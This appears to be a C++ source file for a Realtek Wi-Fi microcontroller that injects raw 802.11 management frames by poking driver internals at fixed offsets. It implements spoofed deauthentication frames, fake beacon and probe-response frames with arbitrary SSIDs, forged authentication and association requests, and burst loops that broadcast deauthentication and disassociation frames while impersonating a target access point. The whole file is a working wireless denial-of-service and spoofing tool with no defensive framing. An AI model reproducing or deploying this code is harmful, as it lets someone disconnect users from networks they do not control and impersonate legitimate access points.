#include "wifi_cust_tx.h"

void wifi_tx_raw_frame(void* frame, size_t length) {
    if (!rltk_wlan_info) return;
    void* ptr = (void*)**(uint32_t**)((uint8_t*)rltk_wlan_info + 0x10);
    if (!ptr) return;
    void* frame_control = alloc_mgtxmitframe((uint8_t*)ptr + 0xae0);

    if (frame_control != 0) {
        update_mgntframe_attrib(ptr, (uint8_t*)frame_control + 8);
        memset((void*)*(uint32_t*)((uint8_t*)frame_control + 0x80), 0, 0x68);
        uint8_t* frame_data = (uint8_t*)*(uint32_t*)((uint8_t*)frame_control + 0x80) + 0x28;
        memcpy(frame_data, frame, length);
        *(uint32_t*)((uint8_t*)frame_control + 0x14) = length;
        *(uint32_t*)((uint8_t*)frame_control + 0x18) = length;
        dump_mgntframe(ptr, frame_control);
    }
}

void wifi_tx_deauth_frame(void* src_mac, void* dst_mac, uint16_t reason) {
    DeauthFrame frame;
    memcpy(&frame.source, src_mac, 6);
    memcpy(&frame.access_point, src_mac, 6);
    memcpy(&frame.destination, dst_mac, 6);
    frame.reason = reason;
    wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
}

size_t wifi_build_beacon_frame(void* src_mac, void* dst_mac, const char* ssid, BeaconFrame& out) {
    memcpy(&out.source, src_mac, 6);
    memcpy(&out.access_point, src_mac, 6);
    memcpy(&out.destination, dst_mac, 6);
    out.ssid_length = 0;
    for (int i = 0; ssid && ssid[i] != '\0' && i < 32; i++) {
        out.ssid[i] = (uint8_t)ssid[i];
        out.ssid_length++;
    }
    return 38 + out.ssid_length;
}

void wifi_tx_beacon_frame(void* src_mac, void* dst_mac, const char* ssid) {
    BeaconFrame frame;
    size_t len = wifi_build_beacon_frame(src_mac, dst_mac, ssid, frame);
    wifi_tx_raw_frame(&frame, len);
}

size_t wifi_build_probe_resp_frame(void* src_mac, void* dst_mac, const char* ssid, ProbeRespFrame& out) {
    memcpy(&out.source, src_mac, 6);
    memcpy(&out.access_point, src_mac, 6);
    memcpy(&out.destination, dst_mac, 6);
    out.ssid_length = 0;
    for (int i = 0; ssid && ssid[i] != '\0' && i < 32; i++) {
        out.ssid[i] = (uint8_t)ssid[i];
        out.ssid_length++;
    }
    return 38 + out.ssid_length;
}

void wifi_tx_probe_resp_frame(void* src_mac, void* dst_mac, const char* ssid) {
    ProbeRespFrame frame;
    size_t len = wifi_build_probe_resp_frame(src_mac, dst_mac, ssid, frame);
    wifi_tx_raw_frame(&frame, len);
}

size_t wifi_build_auth_req(void* sta_mac, void* bssid, AuthReqFrame& out) {
    memcpy(&out.source, sta_mac, 6);
    memcpy(&out.destination, bssid, 6);
    memcpy(&out.bssid, bssid, 6);
    out.auth_algorithm = 0x0000;
    out.auth_sequence = 0x0001;
    out.status_code = 0x0000;
    return sizeof(AuthReqFrame);
}

void wifi_tx_auth_req(void* sta_mac, void* bssid) {
    AuthReqFrame frame;
    size_t len = wifi_build_auth_req(sta_mac, bssid, frame);
    wifi_tx_raw_frame(&frame, len);
}

size_t wifi_build_assoc_req(void* sta_mac, void* bssid, const char* ssid, AssocReqFrame& out) {
    memcpy(&out.source, sta_mac, 6);
    memcpy(&out.destination, bssid, 6);
    memcpy(&out.bssid, bssid, 6);
    out.ssid_length = 0;
    for (int i = 0; ssid && ssid[i] != '\0' && i < 32; i++) {
        out.ssid[i] = (uint8_t)ssid[i];
        out.ssid_length++;
    }
    return sizeof(AssocReqFrame) - (32 - out.ssid_length);
}

void wifi_tx_assoc_req(void* sta_mac, void* bssid, const char* ssid) {
    AssocReqFrame frame;
    size_t len = wifi_build_assoc_req(sta_mac, bssid, ssid, frame);
    wifi_tx_raw_frame(&frame, len);
}

void wifi_tx_broadcast_deauth(void* bssid, uint16_t reason, int burstCount, int interDelayUs) {
    uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    DeauthFrame frame;
    memcpy(&frame.source, bssid, 6);
    memcpy(&frame.access_point, bssid, 6);
    memcpy(&frame.destination, broadcast, 6);
    frame.reason = reason;
    for (int i = 0; i < burstCount; i++) {
        wifi_tx_raw_frame(&frame, sizeof(DeauthFrame));
        if (interDelayUs > 0) delayMicroseconds(interDelayUs);
    }
}

void wifi_tx_broadcast_disassoc(void* bssid, uint16_t reason, int burstCount, int interDelayUs) {
    uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    DisassocFrame frame;
    memcpy(&frame.source, bssid, 6);
    memcpy(&frame.bssid, bssid, 6);
    memcpy(&frame.destination, broadcast, 6);
    frame.reason = reason;
    for (int i = 0; i < burstCount; i++) {
        wifi_tx_raw_frame(&frame, sizeof(DisassocFrame));
        if (interDelayUs > 0) delayMicroseconds(interDelayUs);
    }
}
